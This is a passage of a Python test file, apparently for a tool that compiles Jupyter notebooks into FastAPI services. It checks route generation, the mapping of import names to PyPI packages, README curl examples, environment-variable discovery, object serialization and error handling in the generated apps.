    """`mode = 5` after `def mode()` left a /mode route that always answered
    500 "'int' object is not callable". Only a function whose final binding is
    a plain literal is dropped; a wrapped or redefined one stays."""

    notebook = nbformat.v4.new_notebook()
    for source in (
        "import functools\n"
        "def mode(x: int):\n    return x\n",
        "mode = 5\n",
        "def wrapped(x: int):\n    return x + 1\n"
        "wrapped = functools.lru_cache(wrapped)\n",
        "def again(x: int):\n    return 1\nagain = 3\n"
        "def again(x: int):\n    return x * 2\n",
        "def keep(x: int):\n    return x\n",
    ):
        notebook.cells.append(nbformat.v4.new_code_cell(source))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
paths = {{r.path for r in app.routes}}
assert "/mode" not in paths, paths
assert {{"/wrapped", "/again", "/keep"}} <= paths, paths
assert client.post("/wrapped", json={{"x": 1}}, headers=headers).json() == {{"result": 2}}
assert client.post("/again", json={{"x": 4}}, headers=headers).json() == {{"result": 8}}
assert client.post("/keep", json={{"x": 7}}, headers=headers).json() == {{"result": 7}}
print("REBOUND_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "REBOUND_E2E_OK" in proc.stdout


def test_compile_maps_mismatched_import_names_to_their_pypi_packages(tmp_path):
    """`import skbio`, `cattr`, `win32api`, `gitlab`, `newspaper` and `factory`
    were written to requirements.txt under the import name, which is not the
    installable package (or is a different project); they now map to
    scikit-bio, cattrs, pywin32, python-gitlab, newspaper3k and factory-boy."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import skbio\nimport cattr\nimport win32api\nimport win32con\n"
            "import gitlab\nimport newspaper\nimport factory\n"
            "def f(x: int):\n    return x\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "out"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = {
        line.split("==")[0].strip().lower()
        for line in (output_dir / "requirements.txt").read_text().splitlines()
        if line.strip()
    }
    assert {
        "scikit-bio", "cattrs", "pywin32", "python-gitlab", "newspaper3k", "factory-boy",
    } <= requirements, requirements
    assert not requirements & {"skbio", "cattr", "win32api", "win32con", "gitlab", "newspaper", "factory"}, requirements
    app_source = (output_dir / "app.py").read_text()
    assert "def f(" in app_source or "/f" in app_source


def test_generated_readme_shows_a_runnable_curl_for_the_first_endpoint(tmp_path):
    """The README listed routes only; it now includes a copy-pasteable curl
    (route, X-API-Key header, JSON body built from the function's arguments)
    that really works against the compiled app."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    script = f"""
import re, shlex, sys, json

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")
readme = open("generated/README.md", encoding="utf-8").read()
assert "## Calling an endpoint" in readme, readme[:500]
block = re.search(r"```bash\\n(curl .*?)```", readme, re.S).group(1)
# Run the block through a real shell, with curl replaced by a function that prints its
# arguments as JSON, so ${{NOTEBOOK_API_KEY}} is expanded exactly as a user's shell would.
import os, subprocess
stub = "curl() {{ " + shlex.quote(sys.executable) + " -c 'import sys,json;print(json.dumps(sys.argv[1:]))' \\"$@\\"; }}\\n"
shell = subprocess.run(["bash", "-c", stub + block], capture_output=True, text=True, check=True,
                       env={{**os.environ, "NOTEBOOK_API_KEY": "notebook-to-api-dev-key"}})
parts = ["curl"] + json.loads(shell.stdout)
assert parts[:3] == ["curl", "-X", "POST"] and parts[3].endswith("/add"), parts
headers = {{parts[i + 1].split(": ")[0]: parts[i + 1].split(": ")[1] for i, p in enumerate(parts) if p == "-H"}}
body = json.loads(parts[parts.index("-d") + 1])
assert set(body) == {{"a", "b"}}, body

from generated.app import app
from fastapi.testclient import TestClient

response = TestClient(app).post("/add", json=body, headers=headers)
assert response.status_code == 200 and response.json() == {{"result": body["a"] + body["b"]}}, response.text
print("README_CURL_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "README_CURL_E2E_OK" in proc.stdout


def test_compile_lists_env_vars_read_through_an_os_alias_or_a_constant_key(tmp_path):
    """`import os as o` and `os.environ[KEY_CONST]` read real variables but
    were missing from .env.example and the README; both spellings are now
    found, with required/optional decided exactly as for literal keys."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import os as o\n"
            "TOKEN_KEY = 'SERVICE_TOKEN'\n"
            "REGION_KEY = 'SERVICE_REGION'\n"
            "TOKEN = o.environ[TOKEN_KEY]\n"
            "REGION = o.getenv(REGION_KEY, 'eu')\n"
            "def f(x: int):\n    return x\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    from backend.compiler import _find_notebook_env_vars

    found = {
        entry["name"]: entry["required"]
        for entry in _find_notebook_env_vars(
            ["import os as o\nK='SERVICE_TOKEN'\nR='SERVICE_REGION'\n"
             "a = o.environ[K]\nb = o.getenv(R, 'eu')\n"]
        )
    }
    assert found == {"SERVICE_TOKEN": True, "SERVICE_REGION": False}, found

    output_dir = tmp_path / "out"
    compile_notebook(str(notebook_path), str(output_dir))
    for name in ("SERVICE_TOKEN", "SERVICE_REGION"):
        assert name in (output_dir / ".env.example").read_text()
        assert name in (output_dir / "README.md").read_text()


def test_compiled_app_loads_when_an_annotation_uses_a_type_checking_only_import(tmp_path):
    """`import pandas as pd` under `if TYPE_CHECKING:` plus a quoted
    `"pd.DataFrame"` annotation crashed the app at import with "type object
    'object' has no attribute 'DataFrame'"; the app now starts, the dotted
    parameter accepts any value, and a bare missing name still works."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from typing import TYPE_CHECKING\n"
            "if TYPE_CHECKING:\n    import pandas as pd\n"
            "def size(x: 'pd.DataFrame'):\n    return len(x)\n"
            "def bare(y: 'Undefined'):\n    return y\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
assert client.post("/size", json={{"x": [1, 2, 3]}}, headers=headers).json() == {{"result": 3}}
assert client.post("/bare", json={{"y": 5}}, headers=headers).json() == {{"result": 5}}
assert client.get("/openapi.json", headers=headers).status_code == 200
print("TYPE_CHECKING_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TYPE_CHECKING_E2E_OK" in proc.stdout


def test_compile_still_writes_the_readme_curl_when_an_example_value_is_not_json(tmp_path):
    """The README's curl example json-encodes the function's example payload;
    a bytes (or set) default made that raise TypeError and failed the whole
    compile. The payload now falls back to text and the README is written."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def blob(b: bytes = b'\\xff\\x00', s: set = {1}):\n    return len(b)\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "out"
    compile_notebook(str(notebook_path), str(output_dir))

    readme = (output_dir / "README.md").read_text(encoding="utf-8")
    assert "## Calling an endpoint" in readme
    assert "curl -X POST http://localhost:8000/blob" in readme


def test_compiled_app_supports_a_notebook_reading_the_last_output_underscore(tmp_path):
    """`_` (the previous cell's result) raised NameError when the app was
    imported; it now holds the last non-None bare-expression result, and a
    notebook that assigns `_` itself is left untouched."""

    def build(name, cells):
        notebook = nbformat.v4.new_notebook()
        for source in cells:
            notebook.cells.append(nbformat.v4.new_code_cell(source))
        notebook_path = tmp_path / f"{name}.ipynb"
        with open(notebook_path, "w", encoding="utf-8") as f:
            nbformat.write(notebook, f)
        workdir = tmp_path / name
        workdir.mkdir()
        script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

r = TestClient(app).post("/f", json={{}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}})
print("RESULT", r.status_code, r.json())
"""
        return subprocess.run(
            [sys.executable, "-c", script],
            cwd=str(workdir), capture_output=True, text=True, timeout=60,
        )

    reads = build("reads", ["20 + 1", "TOTAL = _ * 2", "def f():\n    return TOTAL\n"])
    assert "RESULT 200 {'result': 42}" in reads.stdout, reads.stdout + reads.stderr

    own = build("own", ["_ = 7", "def f():\n    return _ + 1\n"])
    assert "RESULT 200 {'result': 8}" in own.stdout, own.stdout + own.stderr


def test_compiled_app_serializes_instances_of_classes_that_declare_slots(tmp_path):
    """An instance of a plain class using __slots__ (no __dict__) was a 500
    "not JSON-serializable"; its slot attributes, inherited ones included
    and unset ones skipped, are now returned like any other object's fields."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "class Base:\n    __slots__ = ('a',)\n"
            "    def __init__(self):\n        self.a = 1\n"
            "class Point(Base):\n    __slots__ = ('x', 'y', 'unset')\n"
            "    def __init__(self):\n        super().__init__()\n        self.x = 2\n        self.y = [Base()]\n"
            "def point():\n    return Point()\n"
            "def plain():\n    class Q:\n        def __init__(self):\n            self.v = 3\n    return Q()\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
point = client.post("/point", json={{}}, headers=headers)
assert point.status_code == 200, point.text
assert point.json() == {{"result": {{"a": 1, "x": 2, "y": [{{"a": 1}}]}}}}, point.text
plain = client.post("/plain", json={{}}, headers=headers)
assert plain.json() == {{"result": {{"v": 3}}}}, plain.text
print("SLOTS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SLOTS_E2E_OK" in proc.stdout


def test_compiled_app_lists_the_items_of_a_notebook_class_that_defines_iter(tmp_path):
    """An instance of a class with __iter__ came back as `{}` (its empty
    __dict__), silently dropping every item; it is now listed. Generators,
    plain objects and Enums keep their existing output."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import enum\n"
            "class Bag:\n"
            "    def __init__(self, label):\n        self.label = label\n"
            "    def __iter__(self):\n        yield 1\n        yield {'k': {2}}\n"
            "class Plain:\n    def __init__(self):\n        self.a = 1\n"
            "class Color(enum.Enum):\n    RED = 'red'\n"
            "def bag():\n    return Bag('x')\n"
            "def nested():\n    return {'bag': Bag('y'), 'plain': Plain(), 'color': Color.RED}\n"
            "def gen():\n    yield 5\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{}}, headers=headers)
    assert response.status_code == 200, (name, response.text)
    return response.json()["result"]

assert call("bag") == [1, {{"k": [2]}}], call("bag")
assert call("nested") == {{"bag": [1, {{"k": [2]}}], "plain": {{"a": 1}}, "color": "red"}}, call("nested")
assert call("gen") == [5]
print("ITER_OBJECT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ITER_OBJECT_E2E_OK" in proc.stdout


def test_compiled_app_starts_when_notebook_parses_command_line_at_import(tmp_path):
    """A notebook calling argparse's parse_args() at the top level exited with
    "unrecognized arguments" under `uvicorn app:app --port 8000`, because it
    saw the server's own flags in sys.argv."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import argparse\n"
            "parser = argparse.ArgumentParser()\n"
            "parser.add_argument('--scale', type=int, default=3)\n"
            "args = parser.parse_args()\n"
            "def scaled(a: int) -> int:\n"
            "    return a * args.scale\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

server_argv = ["uvicorn", "generated.app:app", "--port", "8000"]
sys.argv = list(server_argv)

from generated.app import app
from fastapi.testclient import TestClient

assert sys.argv == server_argv, sys.argv
client = TestClient(app, raise_server_exceptions=False)
ok = client.post(
    "/scaled", json={{"a": 2}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert ok.status_code == 200 and ok.json()["result"] == 6, ok.text

print("ARGV_IMPORT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ARGV_IMPORT_OK" in proc.stdout


def test_requirements_name_pycryptodomex_for_a_cryptodome_import(tmp_path):
    """`from Cryptodome.Cipher import AES` used to write the import name
    `Cryptodome` into requirements.txt, which is not a PyPI distribution, so
    `pip install -r requirements.txt` failed for the whole generated project."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from Cryptodome.Cipher import AES\n"
            "def key_size(n: int) -> int:\n"
            "    return n\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "app"
    compile_notebook(str(notebook_path), str(output_dir))

    lines = [
        line.strip()
        for line in (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
    ]
    names = [line.split("==")[0].lower() for line in lines]
    assert "pycryptodomex" in names, lines
    assert "cryptodome" not in names, lines


def test_compiled_app_has_no_route_for_a_function_the_notebook_deleted(tmp_path):
    """`del helper` (in the same cell or a later one) removes the function,
    yet it still got a route that answered 500 "has no attribute" on every
    call."""

    notebook = nbformat.v4.new_notebook()
    for source in (
        "def keep(a: int) -> int:\n    return a\n",
        "def gone(a: int) -> int:\n    return a\n",
        "def gone_same_cell(a: int) -> int:\n    return a\ndel gone_same_cell\n",
        "del gone\n",
    ):
        notebook.cells.append(nbformat.v4.new_code_cell(source))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
assert client.post("/keep", json={{"a": 1}}, headers=headers).status_code == 200
for name in ("gone", "gone_same_cell"):
    assert client.post("/" + name, json={{"a": 1}}, headers=headers).status_code == 404, name
    assert "/" + name not in app.openapi()["paths"], name
assert "/keep" in app.openapi()["paths"]

print("DELETED_FUNCTION_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DELETED_FUNCTION_OK" in proc.stdout


def test_compiled_app_answers_500_json_when_the_exception_message_has_a_lone_surrogate(tmp_path):
    """An exception message containing a lone surrogate (e.g. from a
    non-UTF-8 filename decoded with surrogateescape) could not be encoded, so
    the 500 came back as plain-text "Internal Server Error" instead of the
    usual {"detail": ...} body."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def bad_name(a: int) -> int:\n"
            "    raise ValueError('cannot open ' + b'caf\\xe9.txt'.decode('utf-8', 'surrogateescape'))\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
response = client.post(
    "/bad_name", json={{"a": 1}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 500, response.status_code
assert response.headers["content-type"].startswith("application/json"), response.text
detail = response.json()["detail"]
assert detail.startswith("'bad_name' raised ValueError: cannot open caf"), detail

print("SURROGATE_ERROR_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SURROGATE_ERROR_OK" in proc.stdout


def test_background_task_reports_a_timeout_raised_by_the_notebook_as_its_own_failure(tmp_path):
    """A background function raising TimeoutError itself (a socket or client
    timing out) was recorded as "Task exceeded its 0s execution timeout" with
    timed_out=True, hiding the real error and naming a limit never set."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def train_model(a: int) -> int:\n"
            "    raise TimeoutError('database connect timed out')\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
started = client.post("/train_model", json={{"a": 1}}, headers=headers)
assert started.status_code == 200, started.text
task = client.get("/tasks/" + started.json()["task_id"], headers=headers).json()
assert task["status"] == "failed", task
assert task["error"] == "database connect timed out", task
assert "timed_out" not in task, task

print("TASK_OWN_TIMEOUT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TASK_OWN_TIMEOUT_OK" in proc.stdout


def test_bare_requires_directive_does_not_write_the_next_code_line_into_requirements(tmp_path):
    """A `# notebook-to-api: requires` comment with no spec matched across the
    newline, so the following line of code (here the `def`) was written into
    requirements.txt and `pip install -r` failed on it."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires\n"
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
            "# notebook-to-api: requires python-dateutil==2.9.0\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "app"
    compile_notebook(str(notebook_path), str(output_dir))

    lines = [
        line.strip()
        for line in (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    assert not any("def " in line or "return" in line for line in lines), lines
    assert "python-dateutil==2.9.0" in lines, lines


def test_bare_requires_directive_is_reported_as_an_ignored_directive():
    from backend.compiler import _find_unrecognized_directives

    found = _find_unrecognized_directives([
        "# notebook-to-api: requires\ndef f():\n    pass\n",
        "# notebook-to-api: requires numpy==1.26.0\n",
    ])

    assert [item["line"] for item in found] == ["# notebook-to-api: requires"]
